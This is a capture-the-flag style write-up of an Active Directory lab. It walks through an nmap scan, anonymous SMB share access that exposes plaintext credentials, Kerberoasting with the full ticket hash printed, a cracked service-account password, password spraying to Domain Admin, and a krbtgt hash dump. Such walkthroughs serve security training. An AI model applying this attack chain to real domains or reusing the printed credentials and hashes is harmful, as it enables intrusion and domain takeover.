- nmap scan

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Active-Directory/MartiniAD]
└─$ cat full.txt          
# Nmap 7.95 scan initiated Tue Dec  1 17:51:26 2026 as: /usr/lib/nmap/nmap --privileged -p- --min-rate 1000 -Pn -v -oN full.txt 10.1.170.50
Increasing send delay for 10.1.170.50 from 0 to 5 due to 21 out of 68 dropped probes since last increase.
Nmap scan report for 10.1.170.50
Host is up (0.20s latency).
Not shown: 65519 filtered tcp ports (no-response)
PORT      STATE SERVICE
53/tcp    open  domain
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
3268/tcp  open  globalcatLDAP
3389/tcp  open  ms-wbt-server
49664/tcp open  unknown
49667/tcp open  unknown
49668/tcp open  unknown
49677/tcp open  unknown
49678/tcp open  unknown
49697/tcp open  unknown
49710/tcp open  unknown

Read data files from: /usr/share/nmap
# Nmap done at Tue Dec  1 17:53:37 2026 -- 1 IP address (1 host up) scanned in 131.58 seconds
```
First enumeration with nmap 


- enumerating smb 

<img width="1633" height="487" alt="image" src="https://github.com/user-attachments/assets/b06ab831-3bdf-43b4-a28e-d9c78c8d5834" />

we can enumerate shares without creds,

<img width="832" height="287" alt="image" src="https://github.com/user-attachments/assets/f88569c3-895a-4662-8ae2-b4e437c4e72e" />


we got a notes.txt on the share 

```
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Active-Directory/MartiniAD]
└─$ cat notes.txt 
- Order more gin for lakeside
- Look for an engagement ring
- Check that notes works from Linux Mint

creds
mprice:*martini*
```
content of the the notes, we got creds 

<img width="1690" height="83" alt="image" src="https://github.com/user-attachments/assets/59a261bd-be64-4e65-ba75-631e9a9b1435" />


- Kerberoasting 

<img width="2560" height="395" alt="image" src="https://github.com/user-attachments/assets/aa480df8-ee67-4ffe-9abe-eecbd1b875d7" />


```
$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS\ATHENA_SVC*$3a5d93f41da8e47e39649a81a344c930$c0259ecf534bf14f16ee83203f51ddaac54883e2687807b119821afe9984ee7da25cabc67878f045bc5dc276bead608f4def56ee52e9fa89dcf50395b5d3972190f044eba5423097ebdf3b9533c054d5b45412c66b5525c0c965b07055d978994c9291445735094ba2a3619e8077052eb5867c5e855fec477a278b5ef8de388340d2e864e7ee03f76a30f5394bb90fa3726c4c306079c3c8cf285761607ce0585343e2a1a0462443a24b92293bf4262e8d0d5dd7e97048c82686347daab892adad58755cbf5e097bd0e7f32440cb2ebd3a6e52fd04d310166e46a421a8ed6959025827ee6229d41eebc3f4023e6847079dd40c942e1d9cce0a52265ecf648344116ff237fb8bfff6fce24257ff24e6c765e311989b69bbc2a4b09fa8334cf57244134bba3765d2a33590ee22d4ce0442b6badfd8b8401e3bc743c5b649785957265613735a50561532ab5ddd264f7716e199776089ee5268ce874e81a47c885420a6095feb05ce2a1721b2606533aeb103d2afa2bb2c08692790120c1966dcad1cda3d8a8546584c0418516a9dc6c217e2f382b5f299099ae8beecfc4b791ece982ed32b41c3ae4f0a1412e7ceb4241ffe601107d47842392e211688b365d0feb820b2e1e752ede9efd2e738c7f85c0a74dd0f956211a672413e073149c3ff33b451c8d5575d31f632462902c50b2e7b13ff8f393e215ae7c3c399525da9881eff5a5a9f2be9077040a818e69169ff0b549f40d0e4df796e0f128cf9ecf31f21d5c80e6b167272eefa6d13304dd2b47876b358b8f46b670d00862c7080fbdfc9ab9b1c9951358999b7650f90a6b93ee624fea9f0335e57aaa0826348e416103b040144a7678e75d94fd5f5851cf90e2f908daac7839b2b4e120d264020f272ff98ac7e15b240da0d6a5569e42fb7ed7289a70287d339398a44a8e6b36c79e2219e63ae7c5e58d5d59ea1bf24e44ffb294ef91a9f7ab3f71209d71ff6dd9f2bef259d5a267bfe450e88f20626d59dc03cfec7988b058942ccf72969af2fcb238a9b86ef02ada4d75d25f4b997a86d41222f7f18859721d9ff950bcec654daa16d86e8874cce78728375dc17ba25d9404bdd14d8772862f7340facb4d995a8e186a17b9714d9ef5320bb8b8cc7b4426ea583dfb5904b9228bbdcf34f4caf8cfd8f972a589cfb2896b205676349a4b12c4a43367286cf0913c61ae9e352c75f410f5ecef813b1862685a97a36ce4161c17ff88f93c9d63e754d8687a09c222096e81885e9ed76596912eb2a325a381c33f2bad6e18709498e98e4fe3d2730d344da5e4d5671ba44b8a04f209132d94e65faf2dcfa5e9915ee99f86a5957c5393e6b3f07021966b9f8b446433cedcf59734d5b9fc408adca52b4fbde1477d73a9b231ca0c82c5e6ad014419d5f08a1386da9c42abf778e4de5d0374f6c413a382461c469a3f6ebb31159ca58cdd71a1e8cb3dde07707b574703d85f19f1f1d6568f2e8d28f30054c56528eb3bbfbb271d9
```

- cracked the hash

<img width="1006" height="1183" alt="image" src="https://github.com/user-attachments/assets/abd2a3ee-e54a-4be9-826a-c293bb205b10" />


```
athena_svc:1dirtymartini
```

<img width="964" height="210" alt="image" src="https://github.com/user-attachments/assets/3ee60b58-2497-4b20-a8b4-05c941829cae" />


- enumerating users

<img width="1518" height="632" alt="image" src="https://github.com/user-attachments/assets/604ecb54-d1bb-4ca8-995c-7694d43c056d" />

export users into a file, then try password spraying. we got Domain Admin 

- Dumping hash 

<img width="1656" height="441" alt="image" src="https://github.com/user-attachments/assets/75188713-2dd6-401c-9902-ba9f9bdecdf4" />


```
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:22ebc290e67668629c8d0812662a9c51:::
```

<img width="1422" height="738" alt="image" src="https://github.com/user-attachments/assets/34d0f74d-9551-462f-a650-a2129315353d" />

